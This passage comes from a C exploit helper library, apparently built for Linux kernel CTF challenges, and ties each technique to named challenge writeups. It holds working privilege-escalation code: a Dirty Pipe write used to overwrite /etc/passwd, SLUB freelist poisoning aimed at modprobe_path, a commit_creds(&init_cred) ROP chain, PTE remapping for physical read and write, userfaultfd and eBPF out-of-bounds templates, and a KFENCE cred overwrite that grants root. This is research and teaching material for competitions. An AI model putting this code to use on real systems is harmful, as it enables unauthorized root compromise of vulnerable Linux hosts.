 *   // 2. Free the vulnerable object (UAF), then free one pipe ring too.
 *   free_pipe_spray(pipes);   // or close a single ring
 *
 *   // 3. Realloc the vulnerable object so it overlaps a pipe_buffer[].
 *   //    Overwrite pipe_buffer->ops or ->page for RIP/arbitrary write.
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2026/b01lers_CTF_2026/Pwn_throughthewall   (kmalloc-1024 UAF reclaim)
 *   - 2025/Codegate_CTF_2025_Preliminary/Pwn_pew (kmalloc-4096 UAF reclaim)
 */

/* ========================================================================== */
/* cross-cache grooming math                                                   */
/* ========================================================================== */

/* Objects per slab page of the given order. Read the target cache's actual
 * order/objsize from /sys/kernel/slab/<cache>/{order,objsize} at runtime. */
static size_t objects_per_slab(size_t object_size, size_t slab_order)
{
    return ((size_t)0x1000 << slab_order) / object_size;
}

/* Example — cross-cache (DirtyCred / Dirty Pagetable):
 *
 *   // 1. Spray the source cache (e.g. msg_msg) so every slab is full.
 *   // 2. Free one object per slab to build a per-slab "hole" pattern.
 *   // 3. Free whole slab pages back to the buddy allocator.
 *   // 4. Spray the target cache (cred_jar / PTE) so it reuses those pages.
 *   // 5. The stale source reference now aliases a target object.
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2022/corCTF_2022/Pwn_Cache_of_Castaways   (isolated-cache cross-cache)
 *   - https://r1ru.github.io/posts/3/           (DirtyCred cross-cache)
 */

/* ========================================================================== */
/* Dirty Pipe                                                                  */
/* ========================================================================== */

/* Write into the page cache of a read-only file (e.g. /etc/passwd).
 *
 * Sequence (see throughthewall / DownUnderCTF Faulty Kernel):
 *   1. open(target, O_RDONLY)
 *   2. pipe(p)
 *   3. fill the pipe ring completely (set PIPE_BUF_FLAG_CAN_MERGE), then
 *      drain it so the ring buffers stay "mergeable"
 *   4. splice(fd, &off, p[1], NULL, 1, 0) with off = target_offset - 1
 *   5. write(p[1], data, size)   -> overwrites page cache at target_offset
 *
 * Limits:
 *   - offset must NOT be page-aligned
 *   - the write must NOT cross a page boundary
 *   - target must be readable and present in page cache
 *   - only page cache is changed (file size/on-disk content untouched)
 *   - kernel must be in the vulnerable Dirty Pipe range (5.8 .. 5.16.x)
 */
static int dirty_pipe_write(const char *path, off_t offset,
                            const void *data, size_t size)
{ // open() + pipe() + splice() + write()
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        die("open dirty pipe target");

    int p[2];
    if (pipe(p) < 0)
        die("pipe dirty");

    /* Fill the entire ring so every buffer is CAN_MERGE, then drain. */
    int pipe_size = fcntl(p[1], F_GETPIPE_SZ);
    for (int i = 0; i < pipe_size; i++)
        if (write(p[1], "A", 1) != 1)
            die("fill pipe");
    for (int i = 0; i < pipe_size; i++) {
        char c;
        if (read(p[0], &c, 1) != 1)
            die("drain pipe");
    }

    off_t off = offset - 1;
    if (splice(fd, &off, p[1], NULL, 1, 0) < 0)
        die("splice");

    if (write(p[1], data, size) != (ssize_t)size)
        die("dirty write");

    close(p[0]);
    close(p[1]);
    close(fd);
    return 0;
}

/* Example — /etc/passwd overwrite (classic Dirty Pipe win):
 *
 *   off_t off = offset_of_first_field;   // not page-aligned
 *   dirty_pipe_write("/etc/passwd", off,
 *                    "root::0:0:root:/root:/bin/sh\n", 30);
 *   system("su root -c 'cat /flag'");
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2026/b01lers_CTF_2026/Pwn_throughthewall    (passwd overwrite)
 *   - 2024/DownUnderCTF_2024/Pwn_Faulty_Kernel    (page cache mapping)
 *   - 2024/IERAE_CTF_2024/Pwn_free2free           (heap overlap -> Dirty Pipe)
 *   - TECHNIQUES.md -> "pipe_buffer / Dirty Pipe"
 */

/* ========================================================================== */
/* SLUB freelist encode/decode (CONFIG_SLAB_FREELIST_HARDENED)                 */
/* ========================================================================== */

/* freelist_ptr_encode(ptr, ptr_addr) = ptr ^ s->random ^ swab(ptr_addr) */
static size_t slub_encode_ptr(size_t ptr, size_t random, size_t obj_addr)
{
    return ptr ^ random ^ __builtin_bswap64(obj_addr);
}

static size_t slub_decode_ptr(size_t encoded, size_t random, size_t obj_addr)
{
    return encoded ^ random ^ __builtin_bswap64(obj_addr);
}

/* Recover the per-slab `random` from one known (encoded, decoded) pair. */
static size_t slub_recover_random(size_t encoded, size_t decoded,
                                  size_t obj_addr)
{
    return encoded ^ decoded ^ __builtin_bswap64(obj_addr);
}

/* Example — freelist poisoning to modprobe_path (Shared_House / KUlele):
 *
 *   // 1. Leak a heap pointer to a free object (e.g. timerfd_ctx / msg_msg).
 *   //    Its encoded freelist value gives: random = enc ^ leaked ^ swab(addr).
 *   size_t random = slub_recover_random(encoded_next, leaked_ptr, obj_addr);
 *
 *   // 2. Corrupt the victim's next pointer so the freelist returns a target.
 *   size_t target = modprobe_path - 0x10;   // account for freelist offset
 *   size_t payload = slub_encode_ptr(target, random, victim_addr);
 *   kwrite(victim_addr, &payload, 8);       // via the bug
 *
 *   // 3. Trigger two allocations of the victim size; the second lands at
 *   //    target, then write "/tmp/x" over modprobe_path and trigger modprobe.
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2020/ASIS_CTF_Quals_2020/Pwn_Shared_House (freelist poisoning)
 *   - 2024/CrewCTF_2024/Pwn_KUlele (timerfd_ctx leak + hardened freelist bypass)
 */

/* ========================================================================== */
/* FG-KASLR / __ksymtab symbol resolution                                      */
/* ========================================================================== */

struct kernel_symbol_view {
    int value_offset;
    int name_offset;
    int namespace_offset;
};

typedef uint32_t (*kread32_fn)(size_t addr);

/* CONFIG_HAVE_ARCH_PREL32_RELOCATIONS: value = &value_offset + value_offset.
 * Walk __ksymtab (+ __ksymtab_strings names) to find commit_creds /
 * prepare_kernel_cred by their "name_offset" strings when FG-KASLR breaks
 * fixed offsets. */
static size_t ksymtab_resolve(kread32_fn kread32, size_t entry)
{
    int value_off = (int)kread32(entry);
    return entry + value_off;
}

/* Example — FG-KASLR bypass (hxp kernel-rop):
 *
 *   // 1. Leak a kernel text pointer and derive kbase.
 *   // 2. Walk __ksymtab for the name "commit_creds":
 *   for (addr = __ksymtab_start; addr < __ksymtab_end; addr += 12) {
 *       size_t val = ksymtab_resolve(kread32, addr);
 *       size_t name = addr + 4 + (int)kread32(addr + 4);
 *       if (!strcmp(kernel_read_str(name), "commit_creds"))
 *           commit_creds = val;
 *   }
 *   // 3. Build a ROP chain with the resolved address.
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2020/hxp_CTF_2020/Pwn_kernel-rop        (FG-KASLR -> __ksymtab -> CC(IC))
 *   - 2021/corCTF_2021/Pwn_Wall_of_Perdition  (RetSpill + __ksymtab)
 */

/* ========================================================================== */
/* PTE / Dirty Pagetable helpers                                               */
/* ========================================================================== */

#define PTE_PRESENT   (1ULL << 0)
#define PTE_RW        (1ULL << 1)
#define PTE_USER      (1ULL << 2)
#define PTE_ACCESSED  (1ULL << 5)
#define PTE_DIRTY     (1ULL << 6)
#define PTE_NX        (1ULL << 63)
#define PTE_PFN_MASK  0x000ffffffffff000ULL

static size_t pte_pfn(size_t pte)
{
    return (pte & PTE_PFN_MASK) >> 12;
}

static size_t pte_set_pfn(size_t pte, size_t pfn)
{
    return (pte & ~PTE_PFN_MASK) | ((pfn << 12) & PTE_PFN_MASK);
}

static size_t pte_set_user_rw(size_t pte)
{
    return pte | PTE_PRESENT | PTE_RW | PTE_USER;
}

static size_t pte_clear_nx(size_t pte)
{
    return pte & ~PTE_NX;
}

/* Example — dirty pagetable (Phantom / d3kcache / heap_master):
 *
 *   // 1. Turn a UAF/dangling-mmap into a PTE-page write.
 *   // 2. Locate the PTE for a chosen virtual address, then remap its PFN
 *   //    to the physical page of modprobe_path / cred / kernel text:
 *   size_t pte = pte_set_pfn(old_pte, target_pfn);
 *   pte = pte_set_user_rw(pte);
 *   pte = pte_clear_nx(pte);
 *   kwrite(pte_addr, &pte, 8);
 *   // 3. Access the aliased virtual address -> physical R/W.
 *
 * Ref: Kernel-Exploit-Dojo
 *   - 2026/0xFUN_CTF_2026/Pwn_Phantom   (stale mmap -> PTE -> physmap scan)
 *   - 2023/D^3CTF_2023/Pwn_d3kcache     (pipe_buffer->page LSB -> struct file)
 *   - 2024/N1CTF_2024/Pwn_heap_master   (DirtyPage + DMA-BUF phys R/W)
 */

/* ========================================================================== */
/* init_cred ROP (commit_creds(&init_cred))                                    */
/* ========================================================================== */

/* Alternative to prepare_kernel_cred(NULL): directly commit &init_cred.
 * Often simpler on kernels where prepare_kernel_cred is awkward to reach. */
static size_t *build_init_cred_rop(size_t kbase, size_t commit_creds,
                                   size_t init_cred, size_t pop_rdi,
                                   size_t kpti_trampoline)
{ // no syscall; builds kernel ROP
    static size_t rop[32];
    size_t i = 0;

    memset(rop, 0, sizeof(rop));
    rop[i++] = pop_rdi;
    rop[i++] = init_cred;
    rop[i++] = commit_creds;
    rop[i++] = kpti_trampoline + 22;
    rop[i++] = 0;
    rop[i++] = 0;
    rop[i++] = (size_t)get_shell;
    rop[i++] = user_cs;
    rop[i++] = user_rflags;
    rop[i++] = user_sp;
    rop[i++] = user_ss;
    return rop;
}

/* Example — kernel ROP with CC(IC) (hxp kernel-rop / The Jumps):
 *   save_state();
 *   // resolve commit_creds & init_cred (fixed offsets or __ksymtab)
 *   size_t *chain = build_init_cred_rop(kbase, commit_creds, init_cred,
 *                                       pop_rdi, kpti_trampoline);
 *   kwrite(rip_target, chain, sizeof(chain));   // via stack overflow / AAW
 * Ref: 2020/hxp_CTF_2020/Pwn_kernel-rop, 2025/NahamCon_CTF_2025/Pwn_The_Jumps
 */

/* ========================================================================== */
/* pt_regs / ret2pt_regs frame                                                  */
/* ========================================================================== */

/* Layout mirrors the kernel stack's saved pt_regs. Used for syscall-entry
 * pivot, kernel_exit trampoline, or fake file_operations -> ret2pt_regs. */
struct pt_regs_view {
    size_t r15, r14, r13, r12;
    size_t rbp, rbx, r11, r10, r9, r8;
    size_t rax, rcx, rdx, rsi, rdi;
    size_t orig_rax, rip, cs, eflags, rsp, ss;
};

static void build_pt_regs(struct pt_regs_view *regs, size_t rip, size_t rsp)
{
    memset(regs, 0, sizeof(*regs));
    regs->rip = rip;
    regs->cs = user_cs;
    regs->rsp = rsp;
    regs->ss = user_ss;
    regs->eflags = user_rflags;
}

/* Example — ret2pt_regs (babyarm / Johnny Sins):
 *   struct pt_regs_view regs;
 *   build_pt_regs(&regs, (size_t)get_shell, user_sp);
 *   kwrite(stack_of_saved_regs, &regs, sizeof(regs));
 *   // kernel returns through the forged pt_regs -> ring3 get_shell
 * Ref: 2022/Star_CTF_2022/Pwn_babyarm, 2025/WannaGame_Championship_2025/Pwn_Johnny_Sins
 */

/* ========================================================================== */
/* stack pivot                                                                 */
/* ========================================================================== */

/* Minimal stack-pivot gadgets; replace addresses from the target vmlinux. */
static size_t gadget_pivot_rsp(size_t kbase, size_t pop_rsp_ret)
{
    return KADDR(pop_rsp_ret, kbase);   /* e.g. `pop rsp; ret` */
}

/* Example — pivot into a fake kernel stack (minecraft / seq_ops pivot):
 *   size_t pivot = gadget_pivot_rsp(kbase, 0xffffffff81000000UL);
 *   size_t fake_stack[..] = { pivot, new_rsp_value, ...rop... };
 *   // RIP = pivot; first "ret" loads new_rsp_value into RSP.
 * Ref: 2022/SUSCTF_2022/Pwn_kqueue's_revenge (seq_operations pivot)
 */

/* ========================================================================== */
/* race / eventfd synchronization                                              */
/* ========================================================================== */

#include <sys/eventfd.h>

static int make_eventfd_barrier(void)
{ // eventfd()
    int fd = eventfd(0, EFD_NONBLOCK);
    if (fd < 0)
        die("eventfd");
    return fd;
}

static void eventfd_wait(int fd)
{ // read()
    uint64_t val;
    (void)read(fd, &val, sizeof(val));
}

static void eventfd_go(int fd)
{ // write()
    uint64_t val = 1;
    (void)write(fd, &val, sizeof(val));
}

/* Example — deterministic race (userfaultfd-style, lkgit):
 *   int gate = make_eventfd_barrier();
 *   // worker: pin_cpu(1); eventfd_wait(gate); <trigger vulnerable op>
 *   // main:   pin_cpu(0); <free/realloc victim>; eventfd_go(gate);
 */

/* ========================================================================== */
/* modify_ldt / ldt_struct                                                      */
/* ========================================================================== */

#include <asm/ldt.h>

/* ldt_struct is 0x10 bytes on x86-64 (kmalloc-16 on older kernels):
 *   struct ldt_struct { struct desc_struct *entries; unsigned int nr_entries; }
 */
static int write_ldt_entry(int entry, const struct user_desc *desc)
{ // modify_ldt(1, ...)
    return syscall(SYS_modify_ldt, 1, desc, sizeof(*desc));
}

static int read_ldt_entry(int entry, void *buf, size_t size)
{ // modify_ldt(0, ...)
    return syscall(SYS_modify_ldt, 0, buf, size);
}

/* Example — ldt_struct overlap -> AAR (kernote):
 *   // 1. Reclaim a freed kmalloc-16 victim with an ldt_struct.
 *   struct user_desc desc = {0};
 *   write_ldt_entry(0, &desc);            // allocates ldt_struct
 *   // 2. Corrupt ldt_struct->entries to point at a kernel address.
 *   kwrite(ldt_struct_addr, &kernel_target, 8);
 *   // 3. modify_ldt(0, buf, n) now copies bytes from kernel_target.
 *   read_ldt_entry(0, leak, 0x8000);      // arbitrary kernel read
 * Ref: 2021/0CTF_TCTF_2021_Finals/Pwn_kernote (AAR via ldt_struct overlap)
 */

/* ========================================================================== */
/* userfaultfd race template                                                   */
/* ========================================================================== */

#include <pthread.h>
#include <poll.h>
#include <sys/ioctl.h>
#include <linux/userfaultfd.h>

struct uffd_region {
    int uffd;
    void *addr;
    size_t len;
    pthread_t handler;
    volatile int armed;
};

static void *userfaultfd_handler(void *arg)
{ // poll() + UFFDIO_COPY
    struct uffd_region *r = arg;
    struct pollfd pfd = {.fd = r->uffd, .events = POLLIN};
    struct uffd_msg msg;
    struct uffdio_copy copy;
    static char page[0x1000];

    while (poll(&pfd, 1, -1) > 0) {
        if (read(r->uffd, &msg, sizeof(msg)) <= 0)
            break;
        r->armed = 1;

        /* >>> run the exploit callback while the victim syscall is blocked
         *     (free / reclaim / edit the vulnerable object) here <<< */

        copy.src = (unsigned long)page;
        copy.dst = msg.arg.pagefault.address & ~(0x1000UL - 1);
        copy.len = 0x1000;
        copy.mode = 0;
        copy.copy = 0;
        if (ioctl(r->uffd, UFFDIO_COPY, &copy) < 0)
            break;
        r->armed = 0;
    }
    return NULL;
}

static struct uffd_region *register_userfaultfd(void *addr, size_t len)
{ // userfaultfd() + UFFDIO_API + UFFDIO_REGISTER
    struct uffd_region *r = calloc(1, sizeof(*r));
    struct uffdio_api api = {.api = UFFD_API};
    struct uffdio_register reg = {
        .range = {.start = (unsigned long)addr, .len = len},
        .mode = UFFDIO_REGISTER_MODE_MISSING,
    };

    r->addr = addr;
    r->len = len;
    r->uffd = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
    if (r->uffd < 0)
        die("userfaultfd");

    if (ioctl(r->uffd, UFFDIO_API, &api) < 0 ||
        ioctl(r->uffd, UFFDIO_REGISTER, &reg) < 0)
        die("uffd register");

    pthread_create(&r->handler, NULL, userfaultfd_handler, r);
    return r;
}

/* Example — userfaultfd race (lkgit / hashbrown):
 *   void *page = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE,
 *                     MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
 *   struct uffd_region *r = register_userfaultfd(page, 0x1000);
 *
 *   // In one thread, trigger a copy_from_user on `page` so it faults and
 *   // blocks; while blocked, free/reclaim the target object, then
 *   // UFFDIO_COPY resumes the syscall -> deterministic race.
 *
 * Ref: 2021/TSG_CTF_2021/Pwn_lkgit, 2021/DiceCTF_2021/Pwn_hashbrown
 * Caveat: unprivileged userfaultfd is disabled/restricted on modern kernels.
 */

/* ========================================================================== */
/* eBPF syscall helpers + instruction macros                                    */
/* ========================================================================== */

#include <linux/bpf.h>

#define BPF_ALU64_REG(OP, DST, SRC) \
    ((struct bpf_insn){.code = BPF_ALU64 | BPF_OP(OP) | BPF_X, \
                       .dst_reg = DST, .src_reg = SRC})
#define BPF_ALU64_IMM(OP, DST, IMM) \
    ((struct bpf_insn){.code = BPF_ALU64 | BPF_OP(OP) | BPF_K, \
                       .dst_reg = DST, .imm = IMM})
#define BPF_ALU32_REG(OP, DST, SRC) \
    ((struct bpf_insn){.code = BPF_ALU | BPF_OP(OP) | BPF_X, \
                       .dst_reg = DST, .src_reg = SRC})
#define BPF_MOV64_REG(DST, SRC)   BPF_ALU64_REG(BPF_MOV, DST, SRC)
#define BPF_MOV64_IMM(DST, IMM)   BPF_ALU64_IMM(BPF_MOV, DST, IMM)
#define BPF_LDX_MEM(SIZE, DST, SRC, OFF) \
    ((struct bpf_insn){.code = BPF_LDX | BPF_SIZE(SIZE) | BPF_MEM, \
                       .dst_reg = DST, .src_reg = SRC, .off = OFF})
#define BPF_STX_MEM(SIZE, DST, SRC, OFF) \
    ((struct bpf_insn){.code = BPF_STX | BPF_SIZE(SIZE) | BPF_MEM, \
                       .dst_reg = DST, .src_reg = SRC, .off = OFF})
#define BPF_JMP_IMM(OP, DST, IMM, OFF) \
    ((struct bpf_insn){.code = BPF_JMP | BPF_OP(OP) | BPF_K, \
                       .dst_reg = DST, .off = OFF, .imm = IMM})
#define BPF_EXIT_INSN() \
    ((struct bpf_insn){.code = BPF_JMP | BPF_EXIT})
#define BPF_EMIT_CALL(FUNC) \
    ((struct bpf_insn){.code = BPF_JMP | BPF_CALL, .imm = FUNC})

static int bpf_syscall(int cmd, union bpf_attr *attr)
{ // bpf()
    return syscall(__NR_bpf, cmd, attr, sizeof(*attr));
}

static int bpf_create_array_map(unsigned key_size, unsigned value_size,
                                unsigned max_entries)
{ // bpf(BPF_MAP_CREATE)
    union bpf_attr attr = {
        .map_type = BPF_MAP_TYPE_ARRAY,
        .key_size = key_size,
        .value_size = value_size,
        .max_entries = max_entries,
    };
    int fd = bpf_syscall(BPF_MAP_CREATE, &attr);
    if (fd < 0)
        die("BPF_MAP_CREATE");
    return fd;
}

static void bpf_update_elem(int mapfd, const void *key, const void *value,
                            uint64_t flags)
{ // bpf(BPF_MAP_UPDATE_ELEM)
    union bpf_attr attr = {
        .map_fd = mapfd,
        .key = (uint64_t)key,
        .value = (uint64_t)value,
        .flags = flags,
    };
    if (bpf_syscall(BPF_MAP_UPDATE_ELEM, &attr) < 0)
        die("BPF_MAP_UPDATE_ELEM");
}

static void bpf_lookup_elem(int mapfd, const void *key, void *value)
{ // bpf(BPF_MAP_LOOKUP_ELEM)
    union bpf_attr attr = {
        .map_fd = mapfd,
        .key = (uint64_t)key,
        .value = (uint64_t)value,
    };
    if (bpf_syscall(BPF_MAP_LOOKUP_ELEM, &attr) < 0)
        die("BPF_MAP_LOOKUP_ELEM");
}

static int bpf_load_prog(struct bpf_insn *insns, size_t insn_cnt,
                         uint32_t prog_type, char *log, size_t log_size)
{ // bpf(BPF_PROG_LOAD)
    union bpf_attr attr = {
        .prog_type = prog_type,
        .insn_cnt = insn_cnt,
        .insns = (uint64_t)insns,
        .license = (uint64_t)"GPL",
        .log_buf = (uint64_t)log,
        .log_size = log_size,
        .log_level = 1,
    };
    int fd = bpf_syscall(BPF_PROG_LOAD, &attr);
    if (fd < 0) {
        log_error("%s", log);
        die("BPF_PROG_LOAD");
    }
    return fd;
}

static void bpf_attach_socket_filter(int progfd)
{ // socketpair() + setsockopt(SO_ATTACH_BPF)
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) < 0)
        die("socketpair");
    if (setsockopt(sv[0], SOL_SOCKET, SO_ATTACH_BPF, &progfd, sizeof(progfd)) < 0)
        die("SO_ATTACH_BPF");
    write(sv[1], "A", 1);      /* run the filter -> map OOB read/write */
    close(sv[0]);
    close(sv[1]);
}

/* Example — eBPF verifier bug -> map OOB -> AAR/AAW (babypf / d3bpf):
 *   int mapfd = bpf_create_array_map(4, 8, 0x100);
 *   struct bpf_insn insns[] = {
 *       BPF_MOV64_REG(BPF_REG_7, BPF_REG_1),          // r7 = skb
 *       BPF_LDX_MEM(BPF_DW, BPF_REG_8, BPF_REG_7, 0), // r8 = skb->data
 *       BPF_MOV64_IMM(BPF_REG_4, -1),
 *       BPF_ALU32_REG(BPF_LSH, BPF_REG_8, BPF_REG_4), // buggy shift -> oob idx
 *       BPF_ALU64_IMM(BPF_MUL, BPF_REG_8, 0x10 - 1),
 *       BPF_ALU64_IMM(BPF_ADD, BPF_REG_8, 0x1),
 *       BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -8), // key = oob index
 *       BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),
 *       BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -8),
 *       BPF_EMIT_CALL(BPF_FUNC_map_lookup_elem),        // r0 = map + oob
 *       BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_0, -16),
 *       BPF_MOV64_IMM(BPF_REG_0, 0),
 *       BPF_EXIT_INSN(),
 *   };
 *   char log[0x10000] = {};
 *   int prog = bpf_load_prog(insns, sizeof(insns)/sizeof(insns[0]),
 *                            BPF_PROG_TYPE_SOCKET_FILTER, log, sizeof(log));
 *   bpf_attach_socket_filter(prog);   // trigger -> map value OOB write
 *
 * Ref: 2022/SECCON_CTF_2022_Quals/Pwn_babypf, 2022/D^3CTF_2022/Pwn_d3bpf
 */

/* ========================================================================== */
/* ret2eBPF (fake bpf_prog -> bpf_prog_run -> ROP)                             */
/* ========================================================================== */

/*
 * ret2eBPF: instead of a verifier bug, forge/corrupt a `struct bpf_prog` so a
 * kernel path calls bpf_prog_run() on it. The fake program's BPF instructions
 * (or a JIT/pivot gadget) move RSP onto a ROP chain. Highly target-specific:
 * struct bpf_prog layout, interpreter/JIT behavior and the trigger path all
 * depend on the target kernel.
 *
 * Example — fake bpf_prog reclaimed by msg_msg (opalfs / niteCTF 2026):
 *   // 1. Cross-cache reclaim a freed slot with a fake `struct bpf_prog`:
 *   //    policy_magic == "POLICY!!" and policy == &fake_prog.
 *   // 2. The kernel calls bpf_prog_run(policy):
 *   //    - the fake prog's eBPF does a stack pivot (r1/r10 -> ROP stack)
 *   //    - ret to commit_creds(&init_cred), then back to ring3.
 *   // 3. Reuse build_init_cred_rop() for the tail.
 *
 * Ref: 2026/niteCTF 2026 opalfs (this archive), plus Dojo eBPF section.
 */

/* ========================================================================== */
/* io_uring (cred spray / restricted I/O bypass)                               */
/* ========================================================================== */

#include <liburing.h>

/* Example — io_uring cred spray + owner-fast-path chmod (RCTF game):
 *   struct io_uring ring;
 *   io_uring_queue_init(0x20, &ring, 0);
 *
 *   // Register a fixed buffer tagged with a pointer to spray/overlap.
 *   struct iovec vecs[] = {{ .iov_base = data, .iov_len = 0x400 }};
 *   __u64 tags[] = { (__u64)target };
 *   io_uring_register_buffers_tags(&ring, vecs, tags, 1);
 *
 *   // After heap overlap, update the tag to redirect writes/reads:
 *   io_uring_register_buffers_update_tag(&ring, 0, vecs, (__u64*)new_tags, 1);
 *
 * Ref: 2022/RCTF_2022/Pwn_game (io_uring cred spray)
 *      2024/UIUCTF_2024/Pwn_Syscalls_2 (io_uring without fd allocation)
 * Note: liburing + kernel >= 5.6; personality API varies by kernel version.
 */

/* ========================================================================== */
/* FUSE page-fault blocking                                                    */
/* ========================================================================== */

/*
 * Where userfaultfd is unavailable, FUSE gives a user-controlled page-fault
 * block: mount a FUSE fs, expose a file backed by a user handler, and block in
 * the read() handler while a victim syscall faults on that file.
 *
 * This needs libfuse and a worker thread; keep it in its own section and adapt
 * per challenge. Skeleton:
 *
 *   static int fuse_read(path, buf, size, off, fi) {
 *       // >>> hold here (eventfd_wait) while main thread grooms the heap <<<
 *       eventfd_wait(gate);
 *       memcpy(buf, filler_page, size);   // resume -> UFFDIO_COPY-like
 *       return size;
 *   }
 *   // mount(fuse_argv); open(mountpoint); read() in victim thread blocks.
 *
 * Ref: 2025/BackdoorCTF_2025/Pwn_vibe-kode (FUSE-assisted kmalloc-4k UAF)
 */

/* ========================================================================== */
/* KFENCE: sampled guarded allocator (Fence2Pwn / kdream)                      */
/* ========================================================================== */
/*
 * KFENCE (CONFIG_KFENCE) is a sample-based memory-error detector. Every
 * kfence.sample_interval (default 100 ms) a gate opens and the next slab
 * allocation from the fast path is served from a dedicated pool of guarded
 * pages. For an exploit this changes the picture:
 *
 *   - sampled objects live on their own page, at a random left/right page
 *     boundary, surrounded by guard pages + pattern redzones;
 *     is_kfence_address() is true for them;
 *   - on free the page is re-protected (kfence_protect), so a plain UAF
 *     read/write faults unless it goes through the vulnerable driver;
 *   - the free list is FIFO (free -> list_add_tail, alloc -> head), the
 *     opposite of SLUB's LIFO, so a UAF slot needs "rotation";
 *   - at >= 75% pool usage, pressure mode skips allocations that share a
 *     calltrace hash.
 *
 * Pool (defaults): CONFIG_KFENCE_NUM_OBJECTS=255,
 *   KFENCE_POOL_SIZE = (255 + 1) * 2 * PAGE_SIZE = 2 MiB,
 *   skip_covered_thresh = 75.
 *
 * Why target it: when SLAB_VIRTUAL + RANDOM_KMALLOC_CACHES + hardened/random
 * freelists block cross-cache, KFENCE objects are real pages outside the
 * slab-virtual ranges, so a freed kfence object can be reclaimed by another
 * type (cred / msg_msg) — the "Fence2Pwn" technique.
 *
 * Ref: https://ecomaikgolf.com/posts/0020--glacierctf2026-kdream/
 *      https://docs.kernel.org/dev-tools/kfence.html
 */

#include <signal.h>
#include <time.h>

#define KFENCE_NUM_OBJECTS_DEFAULT 255
#define KFENCE_SAMPLE_INTERVAL_MS  100
#define KFENCE_SKIP_COVERED_THRESH 75

/* Detect KFENCE: the debugfs stats file exists only when it is enabled. */
static int kfence_enabled(void)
{ // open("/sys/kernel/debug/kfence/stats")
    FILE *f = fopen("/sys/kernel/debug/kfence/stats", "r");
    if (!f)
        return 0;
    fclose(f);
    return 1;
}

/* Time a chosen allocating syscall; the slowest samples land inside a KFENCE
 * gate window (a sampled allocation pays for guard-page setup). In the kdream
 * writeup the probe is setgid(), which forces a cred allocation. */
static uint64_t kfence_calibrate(void (*probe)(void), int samples)
{ // clock_gettime() around probe()
    uint64_t slowest = 0;
    struct timespec a, b;

    for (int i = 0; i < samples; i++) {
        clock_gettime(CLOCK_MONOTONIC, &a);
        probe();
        clock_gettime(CLOCK_MONOTONIC, &b);
        uint64_t dt = (uint64_t)(b.tv_sec - a.tv_sec) * 1000000000ULL
                    + (uint64_t)(b.tv_nsec - a.tv_nsec);
        if (dt > slowest)
            slowest = dt;
    }
    return slowest;
}

/* Example probe: force a cred allocation. setgid() only allocates when the gid
 * actually changes, so adapt to a permitted setgid/setresgid per target. */
static void kfence_probe_cred(void)
{ // setgid()
    setgid(getgid());
}

/* Repeating timer that fires inside the predicted gate window. */
static timer_t kfence_set_timer(int sig)
{ // timer_create(CLOCK_MONOTONIC, SIGEV_SIGNAL) + timer_settime()
    struct sigevent sev = {0};
    struct itimerspec its = {0};
    timer_t t;

    sev.sigev_notify = SIGEV_SIGNAL;
    sev.sigev_signo = sig;
    if (timer_create(CLOCK_MONOTONIC, &sev, &t) < 0)
        die("timer_create");

    its.it_interval.tv_nsec = KFENCE_SAMPLE_INTERVAL_MS * 1000000ULL;
    its.it_value = its.it_interval;
    if (timer_settime(t, 0, &its, NULL) < 0)
        die("timer_settime");
    return t;
}

/* Fill the KFENCE pool toward the 75% pressure threshold.
 * msg64: alloc_size 0x40 -> kmalloc-64 msg_msg, sampled while the gate is on. */
static void kfence_fill_pool(int qid, int count)
{ // msgsnd()
    for (int i = 0; i < count; i++)
        kmalloc_msg_msg(qid, 0x40, i + 1, 'A');
}

/* FIFO rotation: freed objects are queued at the tail and reused from the
 * head. Each alloc+free cycle moves one entry from head to tail, so rotating
 * `ahead` times brings a target freed slot to the head. The alloc/free pair
 * must itself be sampled to move the KFENCE queue (not the SLUB queue). */
static void kfence_rotate_slot(int qid, int ahead)
{ // msgsnd() + msgrcv()
    for (int i = 0; i < ahead; i++) {
        uint64_t tag;
        kmalloc_msg_msg(qid, 0x40, 0x1000 + i, 'R');               // alloc -> head
        (void)read_msg_msg(qid, 0x1000 + i, &tag, sizeof(tag));    // free -> tail
    }
}

/* struct cred, modern kernel (atomic_long_t usage = 8 bytes). Verify offsets
 * against the target vmlinux: uid/gid/suid/sgid/euid/egid/fsuid/fsgid then
 * cap_inheritable/permitted/effective/bset/ambient. */
static void kfence_overwrite_cred(kwrite_fn kwrite, size_t base)
{
    static const uint32_t id_offsets[] = {8, 12, 16, 20, 24, 28, 32, 36};
    static const uint32_t cap_offsets[] = {48, 56, 64, 72, 80};
    uint32_t zero = 0;
    uint64_t full = ~0ULL;

    for (size_t i = 0; i < sizeof(id_offsets) / sizeof(id_offsets[0]); i++)
        kwrite(base + id_offsets[i], &zero, sizeof(zero));
    for (size_t i = 0; i < sizeof(cap_offsets) / sizeof(cap_offsets[0]); i++)
        kwrite(base + cap_offsets[i], &full, sizeof(full));
}

/* Example — Fence2Pwn (GlacierCTF 2026 kdream):
 *
 *   if (!kfence_enabled())
 *       // no KFENCE: use the normal SLUB sections
 *
 *   uint64_t win = kfence_calibrate(kfence_probe_cred, 0x1000); // gate timing
 *   timer_t tick = kfence_set_timer(SIGRTMIN);                  // hit window
 *
 *   int qid = make_msg_queue();
 *   kfence_fill_pool(qid, 0x7f);          // ~75% -> pressure mode
 *
 *   // Free the vulnerable 4K object (UAF); it enters the KFENCE FIFO.
 *   // Rotate so the UAF slot is at the head, then, inside a gate window,
 *   // spray creds (setuid/setgid) so one lands in the UAF slot:
 *   kfence_rotate_slot(qid, ahead);
 *
 *   // Use the dangling driver write to zero IDs and set capabilities:
 *   kfence_overwrite_cred(kwrite, cred_base);
 *   // now euid == 0 and caps are full -> read /flag.txt
 *
 * Ref: https://ecomaikgolf.com/posts/0020--glacierctf2026-kdream/
 *      https://docs.kernel.org/dev-tools/kfence.html
 * Note: exact rotation counts and gate timing are challenge-specific; confirm
